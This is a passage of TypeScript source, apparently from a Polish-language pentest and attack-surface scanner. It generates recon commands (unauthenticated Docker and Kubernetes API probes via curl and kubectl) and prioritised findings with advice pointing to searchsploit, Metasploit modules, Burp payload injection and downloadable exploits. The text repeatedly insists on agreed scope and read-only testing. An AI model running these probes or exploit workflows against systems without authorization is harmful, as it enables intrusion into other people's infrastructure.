        "Banner/wersja z nmap -sV; odpowiedź PING/INFO/GET / bez uwierzytelnienia = krytyczna ekspozycja. Przy błędzie uwierzytelnienia zanotuj wymóg logowania. Nie pobieraj kolekcji/tabel/danych — dowodem jest wersja i fakt dostępu (np. PING/INFO).",
        "banner/wersja + odpowiedź usługi bez uwierzytelnienia lub potwierdzenie wymogu uwierzytelnienia; bez kopiowania danych.",
        "Wyłącznie odczyt metadanych (wersja/status/lista baz bez zawartości); żadnych zapisów ani dumpów; hasła/brute-force tylko w labie z RoE.",
      );
    }
  }
  if (hasPort(2375, 2376, 6443, 10250) || /kubernetes|k8s|docker/.test(stack)) {
    const kCmds: string[] = [];
    if (hasPort(2375, 2376)) {
      kCmds.push(`curl -sk http://${host}:2375/version`);
      kCmds.push(`curl -sk http://${host}:2375/containers/json`);
      kCmds.push(`curl -sk https://${host}:2376/version --insecure`);
    }
    if (hasPort(6443)) {
      kCmds.push(`curl -sk https://${host}:6443/version`);
      kCmds.push(`kubectl --server=https://${host}:6443 --insecure-skip-tls-verify get nodes`);
      kCmds.push(`kubectl --server=https://${host}:6443 --insecure-skip-tls-verify get namespaces`);
    }
    if (hasPort(10250)) kCmds.push(`curl -sk https://${host}:10250/pods --insecure`);
    if (!kCmds.length) kCmds.push(`kubectl cluster-info --request-timeout=5s`);
    tool(
      "kubectl / kube-hunter / curl (Docker API)",
      "sprawdzenie anonimowego dostępu do API Dockera/Kubernetesa (wersja, kontenery, nody, namespace) w trybie read-only.",
      `wykryto sygnały kontenerów/orkiestracji${ports.length ? ` (porty: ${ports.filter(p => [2375, 2376, 6443, 10250].includes(p)).join(", ")})` : ""} — anonimowe API Docker/K8s to często bezpośrednia droga do przejęcia hosta lub klastra.`,
      kCmds.join("\n"),
      "200 z /version lub listą kontenerów/nodów bez tokenu = krytyczny anonimowy dostęp; 401/403 = wymagane uwierzytelnienie (dobrze). Nie wykonuj create/exec/delete — dowodem jest odczyt wersji/listy.",
      "odpowiedź API bez uwierzytelnienia (wersja/lista kontenerów lub nodów) + nagłówki i data.",
      "Wyłącznie odczyt (GET) w RoE; żadnych zmian w kontenerach/klastrze ani exec do kontenerów.",
    );
  }
  const intro = `<b>🧰 Arsenał Kali Linux dla celu ${esc(host)}</b> — narzędzia, komendy i opisy dobrane do sygnałów z tego skanu (${esc(base)}${ports.length ? `, porty: ${esc(ports.slice(0, 15).join(", "))}` : ""}). Kolejność pracy: najpierw walidacja pasywna (nmap/whatweb/curl/dig/TLS), potem testy webowe w Burp Suite i narzędziach dopasowanych do stacku, na końcu PoC 1:1 w labie/kopii. Każda komenda ma przycisk <b>Kopiuj</b>; wynik zapisuj jako dowód (komenda + czas + odpowiedź).`;
  const outro = `<i>Aktywne narzędzia (ffuf/dirsearch/feroxbuster/katana/nikto/nuclei/WPScan/hydra/sqlmap/dalfox/commix/masscan) uruchamiaj wyłącznie w uzgodnionym zakresie (RoE) i z kontrolowanym tempem — bez brute-force, DoS i bez pobierania danych. Pełny tok pracy w Burp Suite i plan testów dla poszczególnych technologii znajdują się w kolejnych sekcjach tej karty; skrót narzędzi jest też w karcie Priorytety.</i>`;
  return `${intro}<br><br>${cards.join("<br><br>")}<br><br>${outro}`;
}
function buildPriorities(f: Facts): Card | null {
  const items: Priority[] = [];
  const add = (severity: Priority["severity"], label: string, detail: string, action?: string, links?: string) => {
    if (!detail) return;
    items.push({ severity, label, detail, action, links });
  };
  const dangling = (f.takeoverDetails || []).filter(d => d.state === "dangling");
  const confirmedTakeover = (f.takeoverDetails || []).filter(d => d.state === "confirmed");
  const takeoverNames = uniq([...(f.takeoverCandidates || []), ...dangling.map(d => d.host), ...confirmedTakeover.map(d => d.host)]);
  if (confirmedTakeover.length) add("critical", "Subdomain takeover — potwierdzony", confirmedTakeover.map(d => `${d.host}${d.service ? ` (${d.service})` : ""}${d.evidence ? ` — ${d.evidence}` : ""}`).join("\n"), "Natychmiast usuń/przekieruj rekord lub odzyskaj zasób w usłudze hostingowej; potwierdź własność domeny.");
  if (dangling.length) add("critical", "Subdomain takeover (kandydaci)", `${dangling.length} nazw z dangling CNAME: ${dangling.slice(0, 12).map(d => `${d.host}${d.service ? ` (${d.service})` : ""}${d.cname ? ` → ${d.cname}` : ""}`).join(", ")}${dangling.length > 12 ? " …" : ""}`, "Sprawdź, czy usługa hostingowa nadal zwalnia nazwę (podana w nawiasie); jeśli tak, przejmij kontrolę u dostawcy lub usuń rekord CNAME.");
  if (f.zoneTransfer?.length) add("critical", "Otwarty transfer strefy (AXFR)", `${f.zoneTransfer.length} rekordów ujawnionych przez serwer DNS`, "Ogranicz AXFR do zaufanych serwerów secondary i przejrzyj ujawnione rekordy.");
  for (const e of (f.exposures || []).slice(0, 8)) {
    add(e.severity, `Ujawniona wrażliwa ścieżka: ${e.path}`, `${e.title}\nDowód (zredagowany): ${e.evidence}`, `${e.why} ${e.action}`);
  }
  if (f.kevCves?.length) {
    const kevMatched = cveMatchedAppsBlockHtml(f, f.kevCves, 8);
    add("critical", "CISA KEV — aktywnie wykorzystywane CVE", `${f.kevCves.length} CVE aktywnie wykorzystywanych w internecie (CISA KEV) — najwyższy priorytet eksploatacji:\n${f.kevCves.slice(0, 10).map(id => { const m = (f.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase()); return m ? cvePriorityLine(m) : id; }).join("\n")}`, "Traktuj jako eksploatowalne: zaplanuj pilną aktualizację i sprawdź ekspozycję usług. Burp Suite: porównaj fingerprint wersji z exploitami poniżej; w Repeaterze wyślij żądanie z payloadem z exploitu (najpierw kopia/test). Terminal: searchsploit <CVE> · msfconsole: search cve:<rrrr-nnnn> ; use <moduł> ; set RHOSTS <cel> ; check. Dla poniższych CVE sugerowane moduły MSF: ${msfModuleHints(f, f.kevCves)}", verifiedLinksHtml(f, f.kevCves) + (kevMatched ? `<br>🎯 <b>CVE KEV → dopasowane aplikacje/wersje — gotowe exploity do pobrania, wyszukiwarki i komendy offline:</b><br>${kevMatched}` : ""));
  }
  if (f.scanNewKev?.length) add("critical", "Nowy KEV od poprzedniego skanu", `Od ostatniego skanu tego celu doszły wpisy CISA KEV: ${f.scanNewKev.join(", ")}`, "Nowa aktywna eksploatacja — priorytetowo potwierdź wersję i wyłącz ekspozycję/załataj; szczegóły delty w Attack surface (🔄).", verifiedLinksHtml(f, f.scanNewKev));
  else if (f.scanScoreDelta !== undefined && f.scanScoreDelta >= 10) add("high", "Ocena powierzchni wzrosła od poprzedniego skanu", `Wzrost o +${f.scanScoreDelta} pkt (localStorage, poprzedni skan tego celu).`, "Zobacz sekcję 🔄 w Attack surface i zweryfikuj, co przybyło (porty/CVE/takeover); nie traktuj samej delty jako porównania międzyródeł przy różnych probe'ach.");
  const highCves = (f.cveDetails || []).filter(c => (c.cvss || 0) >= 9 || c.kev);
  if (highCves.length) {
    const highMatched = cveMatchedAppsBlockHtml(f, highCves.map(c => c.id), 8);
    add("critical", "CVE o krytycznej ocenie (CVSS ≥ 9 / KEV)", highCves.slice(0, 8).map(cvePriorityLine).join("\n"), "Ustal, czy podatna wersja jest faktycznie wystawiona; jeśli tak, patchuj lub ogranicz dostęp. Burp Suite: w HTTP history znajdź żądania do podatnej aplikacji, wyślij do Repeatera i wstrzyknij payload z exploitu (1:1), obserwuj odpowiedź/czasy; Intruder tylko na parametrze z PoC. Terminal: searchsploit <CVE> · msfconsole: search cve:<rrrr-nnnn> ; use <moduł> ; set RHOSTS <cel> ; check. Dla poniższych CVE sugerowane moduły MSF: ${msfModuleHints(f, highCves.map(c => c.id))}", verifiedLinksHtml(f, highCves.map(c => c.id)) + (highMatched ? `<br>🎯 <b>Krytyczne CVE → dopasowane aplikacje/wersje — gotowe exploity (pobranie → wyszukiwarki → offline):</b><br>${highMatched}` : ""));
  }
  else if (f.cves?.length) {
    const topCves = [...(f.cveDetails || [])].sort((a, b) => (b.kev ? 1 : 0) - (a.kev ? 1 : 0) || (b.cvss || 0) - (a.cvss || 0) || (b.epss || 0) - (a.epss || 0));
    const detail = topCves.length ? `\n${topCves.slice(0, 8).map(cvePriorityLine).join("\n")}` : "";
    const cveMatched = cveMatchedAppsBlockHtml(f, f.cves, 8);
    add("high", "Wykryte CVE", `${f.cves.length} CVE${f.epssMax !== undefined ? ` · max EPSS ${(f.epssMax * 100).toFixed(2)}%${f.epssCve ? ` (${f.epssCve})` : ""}` : ""}${detail}`, "Zweryfikuj trafność dopasowania i priorytetyzuj według EPSS/CVSS oraz ekspozycji sieciowej. Burp Suite: dopasuj żądania HTTP do podatnej usługi i sprawdź, czy wersja pasuje do exploitów poniżej. Terminal: searchsploit <CVE> · msfconsole: search cve:<rrrr-nnnn> ; use <moduł> ; set RHOSTS <cel> ; check.", verifiedLinksHtml(f, f.cves) + (cveMatched ? `<br>🎯 <b>CVE → dopasowane aplikacje/wersje — gotowe exploity do pobrania, wyszukiwarki i komendy offline:</b><br>${cveMatched}` : ""));
  }
  if (f.cpeCveCount) {
    const cpeCveIds = uniq(Object.values(f.cpeCves || {}).flat());
    const cpeDetail = cpeCveIds.length ? `\n${cpeCveIds.slice(0, 8).map(id => { const m = (f.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase()); return m ? cvePriorityLine(m) : id; }).join("\n")}` : "";
    const cpeIds = cpeCveIds.length ? cpeCveIds : Object.values(f.cpeCves || {}).flat();
    const cpeMatched = cveMatchedAppsBlockHtml(f, cpeIds, 8);
    add("high", "CVE dopasowane do aplikacji (CPE/wersja)", `${f.cpeCveCount} CVE po CPE/wersji${cpeDetail}`, "Sprawdź kartę CPE→NVD/CIRCL, potwierdź wersję i oceń, czy usługa jest publicznie dostępna. Burp Suite: przechwyć nagłówki Server/X-Powered-By, dopasuj wersję do exploitów poniżej.", verifiedLinksHtml(f, cpeIds) + (() => { const v = appVersionExploitHtml(f, 8); return v ? `<br>🎯 <b>Gotowe exploity/payloady dla wykrytych wersji aplikacji (do pobrania lub wyszukiwarki):</b><br>${v}` : ""; })() + (cpeMatched ? `<br>🎯 <b>CVE (CPE/wersja) → dopasowane aplikacje — bezpośrednie pobrania i wyszukiwarki:</b><br>${cpeMatched}` : ""));
  }
  const eolHits = (f.eolStatus || []).filter(e => !e.supported);
  if (eolHits.length) add("high", "Wersje po End-of-Life", eolHits.map(e => `${e.name} ${e.version}${e.eol ? ` — EOL od ${e.eol}` : ""}`).join("\n"), "Produkt po EOL nie otrzymuje poprawek bezpieczeństwa — zaplanuj aktualizację/migrację i ogranicz ekspozycję do czasu wdrożenia. Burp Suite: oznacz żądania do tej usługi kolorem (Highlight) i traktuj je jako pierwsze przy ręcznym fuzzingu.");
  const staleWp = (f.wpChecks || []).filter(c => c.outdated);
  if (staleWp.length) add(staleWp.some(c => c.kind === "plugin") ? "high" : "medium", "Nieaktualne wtyczki / motywy WordPress", staleWp.map(c => `${c.kind === "plugin" ? "wtyczka" : "motyw"} ${c.slug}: ${c.detected}${c.latest ? ` → ${c.latest}` : ""}${c.lastUpdated ? ` (ostatnia aktualizacja ${c.lastUpdated})` : ""}`).join("\n"), "Zaktualizuj komponenty WordPress do najnowszych wersji i sprawdź CVE w WPScan/NVD; usuń wtyczki porzucone lub nieużywane. Burp Suite: użyj Intrudera (zakładka Intruder) na parametrze ?ver= z listą wersji z katalogu WP, aby potwierdzić wersje wykrytych komponentów.");
  const criticalPorts = (f.portDetails || []).filter(p => portInfo(p.port).risk === "critical");
  const highPorts = (f.portDetails || []).filter(p => portInfo(p.port).risk === "high");
  if (criticalPorts.length) add("critical", "Krytycznie ryzykowne usługi", criticalPorts.map(p => `${portLabel(p.port)}${p.product ? ` (${p.product}${p.version ? ` ${p.version}` : ""})` : ""}`).join(", "), "Zablokuj publiczny dostęp lub dodaj uwierzytelnianie/VPN; sprawdź konfigurację i wersję usługi. Burp Suite: dla usług HTTP na tych portach użyj Repeatera do ręcznego sprawdzenia banneru i domyślnych danych (tylko na systemach z uprawnieniem).");
  if (highPorts.length) add("high", "Wysokie ryzyko ekspozycji portów", highPorts.map(p => portLabel(p.port)).join(", "), "Ogranicz dostęp do zaufanych adresów i zweryfikuj, czy usługa musi być publiczna.");
  if (f.riskyServices?.length && !criticalPorts.length && !highPorts.length) add("high", "Ryzykowne usługi", f.riskyServices.join(", "), "Sprawdź, czy usługi muszą być wystawione publicznie.");
  if (f.dnsblListed?.length) {
    const detailLines = (f.dnsblListedDetails || []).slice(0, 8).map(d => `${d.kind} ${d.target} — ${d.name}${d.codes.length ? ` (kody: ${d.codes.join(", ")}${d.meanings.length ? ` — ${d.meanings.join("; ")}` : ""})` : ""}`);
    const detail = detailLines.length ? detailLines.join("\n") : `${f.dnsblListed.length} list: ${f.dnsblListed.slice(0, 8).join(", ")}`;
    const delistLinks = uniq((f.dnsblListedDetails || []).map(d => { const z = [...DNSBL_IP_ZONES, ...DNSBL_DOMAIN_ZONES].find(z2 => z2.zone === d.zone); return z?.removal ? `${esc(d.name)}: ${linkHtml(z.removal, "delista")}` : null; }).filter(Boolean) as string[]).slice(0, 6);
    const dnsblSev: Priority["severity"] = (f.dnsblListedDetails || []).some(d => d.severity === "critical") ? "critical" : (f.dnsblListedDetails || []).some(d => d.severity === "high") ? "high" : (f.dnsblListedDetails || []).some(d => d.severity === "medium") ? "medium" : "low";
    add(dnsblSev, "Obecność na blacklistach", `${detail}${f.dnsblScore !== undefined ? `\nIndeks DNSBL: ${f.dnsblScore}/100` : ""}`, f.dnsblAdvice?.length ? f.dnsblAdvice.slice(0, 4).join(" ") : "Sprawdź reputację nadawcy i skrzynki; po naprawie przyczyny złóż wniosek o usunięcie.", delistLinks.length ? `<br>🧹 <b>Linki delisty:</b> ${delistLinks.join(" · ")}` : undefined);
  }
  else if ((f.dnsblScore || 0) >= 30) add("medium", "Wysoki indeks DNSBL", `${f.dnsblScore}/100 mimo braku wpisów w zwróconym zestawie`, "Niektóre listy blokują publiczne resolvery — zweryfikuj reputację przez własny resolver lub panel operatora.");
  if (f.corsIssues?.length) add("high", "Problemy CORS", f.corsIssues.slice(0, 6).join("\n"), "Ogranicz Access-Control-Allow-Origin do zaufanych źródeł; nie łącz wildcard z credentials. Burp Suite: w Repeaterze zmień Origin na obcy host i sprawdź, czy odpowiedź zwraca ACAO/ACAC — to potwierdza podatność.");
  if ((f.infoDisclosure?.length || 0) >= 3) add("low", "Nagłówki ujawniają informacje", f.infoDisclosure!.slice(0, 6).join("\n"), "Ukryj wersje i hosty wewnętrzne w nagłówkach produkcyjnych (Server, X-Powered-By, X-Debug-Token).");
  if (f.subdomainRisk && f.subdomainRisk.score >= 50) add(f.subdomainRisk.score >= 75 ? "critical" : "high", "Wysokie ryzyko subdomen", `${f.subdomainRisk.score}/100 · ${f.subdomainRisk.label}${f.nsProviderGroups?.length ? ` · NS: ${f.nsProviderGroups.slice(0, 5).map(g => `${g.provider} (${g.hosts.length})`).join(", ")}` : ""}`, "Przejrzyj dangling CNAME, delegacje NS, panele administracyjne i środowiska nieprodukcyjne; usuń osierocone rekordy.");
  if (/^invalid/i.test(f.rpkiStatus || "")) add("high", "RPKI — ogłoszenie niezgodne z ROA", `${f.rpkiStatus}${f.rpkiRoas?.length ? ` · ROA: ${f.rpkiRoas.join(", ")}` : ""}`, "Zweryfikuj origin ASN i maxLength; niezgodność może być błędem konfiguracji lub próbą przejęcia prefiksu.");
  if (f.mixedContent?.length) add("medium", "Mixed content na stronie HTTPS", `${f.mixedContent.length} zasobów/łączy HTTP: ${f.mixedContent.slice(0, 8).join(", ")}`, "Przenieś wszystkie zasoby na HTTPS; przeglądarki mogą blokować aktywne zasoby HTTP.");
  if (f.sriIssues?.length) add("low", "Brak SRI dla zasobów zewnętrznych", `Hosty bez integrity: ${f.sriIssues.slice(0, 8).join(", ")}`, "Dodaj integrity + crossorigin dla krytycznych bibliotek CDN lub hostuj je lokalnie.");
  if (f.passwordFormCacheIssue) add("high", "Pola hasła bez no-store/private", f.passwordFormCacheIssue, "Ustaw Cache-Control: no-store (lub private, no-store) dla stron logowania i odpowiedzi zawierających dane uwierzytelniające.");
  if (f.htmlSecrets?.length) add(f.htmlSecrets.length >= 3 ? "critical" : "high", "Potencjalne sekrety / tokeny w HTML", `${f.htmlSecrets.length} podejrzanych wartości (zredagowane):\n${f.htmlSecrets.slice(0, 8).join("\n")}${f.htmlSecrets.length > 8 ? "\n…" : ""}`, "Zweryfikuj każdą wartość ręcznie; jeśli to prawdziwe klucze — natychmiast rotuj i usuń je z kodu oraz historii repozytorium. Burp Suite: sprawdź, czy klucz tokenu występuje w odpowiedziach API (Target → HTTP history → filtr tokenu); nie wysyłaj go nigdzie indziej.");
  if (f.pageFindings?.length) {
    const passwordToForeign = f.pageFindings.filter(p => /polem hasła|pola hasła/i.test(p) && /zewnętrzn/i.test(p));
    const baseHref = f.pageFindings.filter(p => /<base href>/i.test(p));
    const others = f.pageFindings.filter(p => !passwordToForeign.includes(p) && !baseHref.includes(p));
    if (passwordToForeign.length) add("critical", "Formularz z hasłem wysyła dane do obcego hosta", passwordToForeign.join("\n"), "Możliwy phishing/fałszywy formularz lub wstrzyknięcie — natychmiast zweryfikuj HTML, action formularza i certyfikat; sprawdź, czy strona nie została zmodyfikowana.");
    if (baseHref.length) add("high", "Zewnętrzny <base href>", baseHref.join("\n"), "Usuń lub popraw <base href>; zewnętrzny base potrafi przekierować względne linki, formularze i skrypty do obcego hosta.");
    if (others.length) add(others.some(p => /iframe/i.test(p)) ? "medium" : "low", "Ryzyka frontendu w HTML", others.slice(0, 8).join("\n"), "Ogranicz zaufane hosty (CSP frame-src/connect-src/form-action), dodaj rel=\"noopener noreferrer\" do target=_blank i zweryfikuj zewnętrzne zależności.");
  }
  if (f.pageInfo?.sourceMaps?.length) add("low", "Source maps ujawnione publicznie", f.pageInfo.sourceMaps.slice(0, 6).join("\n"), "Wyłącz publikację map źródeł na produkcji (albo chroń je), aby utrudnić odtworzenie kodu aplikacji.");
  const riskyForm = (f.formFindings || []).filter(line => /GET|CSRF|action po HTTP|hasło w query/i.test(line));
  if (riskyForm.length) add(riskyForm.some(line => /POST|GET/i.test(line) && /hasło|password/i.test(line)) ? "high" : "medium", "Formularze — metoda / CSRF / cache", riskyForm.slice(0, 6).join("\n"), "Wymuś POST + HTTPS dla formularzy z hasłem, dodaj token CSRF i walidację po stronie serwera; nie loguj danych z query string. Burp Suite: Podczas przechwytywania logowania sprawdź, czy hasło trafia wyłącznie po HTTPS i czy token CSRF jest rotowany.");
  if (f.bgpVisibility6 && f.bgpVisibility6.fullTable > 0 && f.bgpVisibility6.notSeeing / f.bgpVisibility6.fullTable > 0.2) add("low", "Niska widoczność IPv6 w RIS", `${f.bgpVisibility6.notSeeing}/${f.bgpVisibility6.fullTable} peerów nie widzi prefiksu IPv6`, "Sprawdź ogłaszanie i filtry IPv6, jeśli prefiks powinien być globalnie widoczny.");
  if (f.bgpVisibility && f.bgpVisibility.fullTable > 0 && f.bgpVisibility.notSeeing / f.bgpVisibility.fullTable > 0.2) add("medium", "Niska widoczność BGP w RIS", `${f.bgpVisibility.notSeeing}/${f.bgpVisibility.fullTable} peerów nie widzi prefiksu (${f.bgpVisibility.probes} probe’ów)`, "Sprawdź, czy prefiks jest poprawnie ogłaszany i filtrowany; krótki zasięg może być celowy (anycast/CDN).");
  if ((f.bgpRecent?.total || 0) > 100) add("low", "Duża liczba zmian BGP", `${f.bgpRecent!.announce} ogłoszeń · ${f.bgpRecent!.withdraw} wycofań w ~2 dni`, "Flapping lub częste zmiany mogą wskazywać niestabilność routingu; skoreluj z kartą RIPEstat.");
  if (f.bgpRecent?.flapping?.length) add("medium", "Flapping / niestabilność BGP", f.bgpRecent.flapping.slice(0, 8).join("\n"), "Naprzemienne announce/withdraw może być awarią, maintenance lub celowym zaburzeniem routingu — sprawdź logi operatora i czasy zdarzeń.");
  const originTimeline = f.bgpOriginTimeline || [];
  const originTimelineSet = uniq(originTimeline.map(e => e.origin));
  if (originTimelineSet.length > 1) add("medium", "Zmiany originu BGP w historii", `Historycznie ogłaszane originy: ${originTimelineSet.join(", ")} (${originTimeline.length} okresów)`, "Zweryfikuj, czy zmiany originu były planowaną migracją; nieoczekiwana zmiana może wskazywać błąd lub przejęcie prefiksu.");
  else if (originTimeline.length > 1) add("low", "Wiele okresów ogłaszania BGP", `${originTimeline.length} okresów dla originu ${originTimelineSet[0] || "?"}`, "Sprawdź, czy przerwy w ogłaszaniu prefiksu były zamierzone (prace serwisowe lub celowe wycofanie ogłoszenia).");
  const bgpOriginsLg = uniq((f.bgpLgOrigins || []).filter(Boolean));
  const bgpOriginsHist = uniq((f.bgpOrigins || []).filter(Boolean));
  if (bgpOriginsLg.length && bgpOriginsHist.length && !bgpOriginsLg.some(o => bgpOriginsHist.includes(o))) add("medium", "Niezgodność originu BGP (LG vs historia)", `LG: ${bgpOriginsLg.join(", ")} · historia: ${bgpOriginsHist.join(", ")}`, "Porównaj aktualne ogłoszenia w looking glass z historią RIS; rozbieżność może oznaczać zmianę trasy lub przejęcie.");
  if ((f.otxMalwareCount || 0) > 0 || (f.otxUrlCount || 0) > 0) {
    const bits: string[] = [];
    if (f.otxMalwareCount) bits.push(`${f.otxMalwareCount} próbek malware`);
    if (f.otxUrlCount) bits.push(`${f.otxUrlCount} URL-i w pulsach`);
    if (f.otxAuthors?.length) bits.push(`autorzy: ${f.otxAuthors.slice(0, 5).join(", ")}`);
    add((f.otxMalwareCount || 0) > 10 ? "high" : "medium", "AlienVault OTX — powiązania zagrożeń", bits.join(" · "), "Przejrzyj pulsy i próbki w OTX, skoreluj z logami; pamiętaj, że wpisy mogą dotyczyć współdzielonego IP/hostingu (false positive).");
  }
  if (f.torRelay) add("high", "Węzeł Tor", f.torRelay, "Zweryfikuj, czy to oczekiwana rola hosta; ruch może być blokowany przez usługi i WAF.");
  if ((f.spamAppears || 0) > 0) add("medium", "StopForumSpam", `${f.spamAppears} zgłoszeń spam${f.spamFrequency ? ` · częstotliwość ${f.spamFrequency}` : ""}`, "Sprawdź logi rejestracji/kontaktu i zabezpiecz formularze.");
  if (f.openAdminPanels?.length) add("high", "Publiczne panele administracyjne", f.openAdminPanels.slice(0, 20).join(", "), "Ogranicz dostęp (VPN/IP allowlist), włącz MFA i sprawdź domyślne dane logowania. Burp Suite: przechwyć logowanie do panelu (Proxy → Intercept), sprawdź politykę haseł/MFA i nie testuj brute-force bez pisemnej zgody.");
  const sessionCookieIssues = (f.cookieIssues || []).filter(issue => /sesyj|session|auth|token|sid|jwt|remember/i.test(issue));
  if (sessionCookieIssues.length) add("high", "Cookies sesyjne bez flag", sessionCookieIssues.slice(0, 8).join("\n"), "Ustaw Secure, HttpOnly i SameSite dla cookies uwierzytelniających. Burp Suite: Target → HTTP history → Cookies — wyfiltruj brakujące flagi i porównaj sesje przed/po logowaniu (fixation/rotation).");
  else if (f.cookieIssues?.length) add("medium", "Problemy z flagami cookies", f.cookieIssues.slice(0, 8).join("\n"), "Popraw atrybuty Secure/HttpOnly/SameSite i prefiksy cookie.");
  const riskyMethods = (f.httpMethods || []).filter(m => ["PUT", "DELETE", "TRACE", "CONNECT"].includes(m));
  if (riskyMethods.length) add("high", "Ryzykowne metody HTTP", riskyMethods.join(", "), "Wyłącz nieużywane metody na serwerze/proxy i sprawdź kontrolę dostępu. Burp Suite: w Repeaterze wyślij OPTIONS/TRACE/PUT na spokojny endpoint i porównaj statusy z GET.");
  if (f.dmarcPolicy === "brak") add("medium", "Brak rekordu DMARC", `Nie wykryto rekordu _dmarc${f.dmarcInherited ? " (sprawdź domenę organizacyjną)" : ""} — potwierdź: dig +short TXT _dmarc.${f.baseDomain || f.hostname || "<domena>"}`, "Opublikuj DMARC (najpierw p=none z rua do raportów, potem quarantine/reject) i skonfiguruj SPF/DKIM, aby chronić domenę przed spoofingiem.");
  else if ((f.dmarcPolicy && /^(none)/i.test(f.dmarcPolicy)) || f.dmarcTestMode) add("medium", "DMARC nie egzekwuje polityki", `Polityka: ${f.dmarcPolicy}${f.dmarcTestMode ? " · tryb testowy t=y (nie egzekwuje)" : ""}${f.dmarcInherited ? " · rekord z domeny organizacyjnej" : ""}${f.dmarcSp ? ` · sp=${f.dmarcSp}` : ""}`, "Krok po kroku: 1) sprawdź raporty DMARC (rua) i popraw SPF/DKIM, 2) ustaw p=quarantine i obserwuj ruch, 3) docelowo p=reject; tryb testowy t=y wyłącz po analizie.");
  if (f.spfPolicy === "brak") add("medium", "Brak rekordu SPF", `Nie wykryto polityki SPF (potwierdź: dig +short TXT ${f.baseDomain || f.hostname || "<domena>"})`, "Opublikuj rekord SPF z pełną listą legalnych źródeł poczty i zakończeniem -all (lub ~all na czas wdrożenia); powyżej 10 zapytań DNS uprość drzewo include.");
  if (spfPolicyPermissive(f.spfPolicy)) add("medium", "Permisywny SPF", `Polityka: ${f.spfPolicy} — źródła spoza listy nie są odrzucane`, "Zmień na -all (lub ~all na czas wdrożenia), dodaj wszystkie legalne źródła poczty i zweryfikuj łańcuch include/redirect.");
  if (f.caaChecked && !f.caaRecords?.length) add("low", "Brak rekordu CAA", `Nie wykryto ograniczeń wystawców certyfikatów dla ${f.hostname || "<domena>"} — każdy publiczny CA może wydać certyfikat`, "Dodaj rekord CAA (np. 0 issue \"letsencrypt.org\" i 0 issuewild) oraz iodef do zgłaszania nieautoryzowanych prób wystawienia certyfikatu.");
  else if (f.caaRecords?.length && !f.caaRecords.some(r => /\bissue(?:wild)?\b/i.test(r))) add("medium", "CAA bez ograniczenia wystawców", f.caaRecords.slice(0, 4).join("; "), "Rekord CAA zawiera tylko tagi informacyjne (np. iodef) — dodaj co najmniej issue/issuewild dla zaufanych CA, inaczej każdy CA może wystawić certyfikat.");
  if ((f.spfLookupCount || 0) > 10) add("medium", "SPF przekracza limit DNS", `${f.spfLookupCount} zapytań w odczytanym drzewie (limit 10)`, "Zredukuj liczbę mechanizmów include/redirect, aby uniknąć permerror i utraty dostarczalności.");
  if ((f.certExpired || 0) > 0) add("high", "Wygasłe certyfikaty w CT", `${f.certExpired} wygasłych certyfikatów`, "Sprawdź, czy wygasły certyfikat jest nadal używany przez usługę; odśwież łańcuch TLS.");
  if (f.securityScore !== undefined && f.securityScore < 75) add(f.securityScore < 50 ? "high" : "medium", "Nagłówki bezpieczeństwa", `Ocena ${f.securityScore}% (${(f.securityHeadersFound || []).length}/${f.securityHeaderCount || 0})${f.securityHeadersMissing?.length ? ` · brak: ${f.securityHeadersMissing.slice(0, 8).join(", ")}` : ""}`, "Wdróż CSP, HSTS, X-Content-Type-Options, Referrer-Policy i ochronę ramek; przejrzyj uwagi do konfiguracji.");
  if (f.emailSecurity && /^(Wymaga poprawy|Niepełne dane DNS)$/i.test(f.emailSecurity)) add("medium", "Ochrona e-mail", f.emailSecurity, "Skonfiguruj SPF, DMARC i DKIM oraz rozważ MTA-STS/BIMI; sprawdź kartę e-mail.");
  if (f.domainAgeDays !== undefined && f.domainAgeDays < 30) add("medium", "Młoda domena", `Wiek: ${f.domainAgeDays} dni`, "Krótki wiek domeny bywa sygnałem phishingu lub świeżej infrastruktury; zweryfikuj właściciela i historię.");
  if (f.domainExpiryDays !== undefined && f.domainExpiryDays < 30 && f.domainExpiryDays >= 0) add("medium", "Domena wygasa", `Za ${f.domainExpiryDays} dni (${f.domainExpires || "brak daty"})`, "Odśwież rejestrację i włącz auto-renew, aby uniknąć przejęcia domeny.");
  if (f.bgpMoas) add("medium", "MOAS / wiele originów BGP", (f.bgpOrigins || []).join(", "), "Zweryfikuj, czy wiele originów jest zamierzone; MOAS może wskazywać na błąd routingu lub przejęcie prefiksu.");
  if (f.wildcardDns) add("low", "Wildcard DNS", `Losowe nazwy rozwiązują się do: ${f.wildcardDns}`, "Wildcard utrudnia wykrywanie subdomen; potwierdź, czy jest zamierzony, i filtruj fałszywe trafienia.");
  const endpoints = f.pageInfo?.endpoints || [];
  if (endpoints.length) add("low", "Endpointy/API ujawnione w JS", `${endpoints.length} ścieżek, m.in.: ${endpoints.slice(0, 8).join(", ")}${f.pageInfo?.jsFiles?.length ? `\nPliki JS przeanalizowane: ${f.pageInfo.jsFiles.length} (${f.pageInfo.jsFiles.map(j => j.url.split("/").pop()).slice(0, 5).join(", ")})` : ""}`, "Sprawdź autoryzację, walidację i rate limiting na ujawnionych endpointach. Burp Suite: wyślij endpointy do Intrudera (test IDOR/PUT/DELETE po zmianie tokenu) i do Repeatera z payloadami z sekcji exploitów. Kali: katana (crawl JS), ffuf/dirsearch (odkrywanie ścieżek), Autorize.");
  const jsParams = f.pageInfo?.params || [];
  if (jsParams.length) add("low", "Parametry z JS i formularzy do testów", `${jsParams.length} parametrów: ${jsParams.slice(0, 20).join(", ")}${jsParams.length > 20 ? " …" : ""}`, "Dla każdego parametru sprawdź walidację i kontekst: XSS (dalfox / Burp Repeater), wstrzyknięcia poleceń (commix — tylko w RoE), SQLi/NoSQLi (sqlmap), SSRF/otwarte przekierowanie (Collaborator / interactsh-client).");
  if (f.pageInfo?.jsLibraries?.length) add("medium", "Biblioteki JS z wersją (analiza treści plików)", `${f.pageInfo.jsLibraries.slice(0, 15).join(", ")}${f.pageInfo.jsLibraries.length > 15 ? " …" : ""}`, "Stare wersje bibliotek frontendowych mają znane CVE (jQuery, Bootstrap, Angular, React, Lodash) — porównaj z NVD/OSV/Retire.js i zaktualizuj; w Burpie sprawdź, czy wersja odpowiada faktycznie ładowanemu plikowi.");
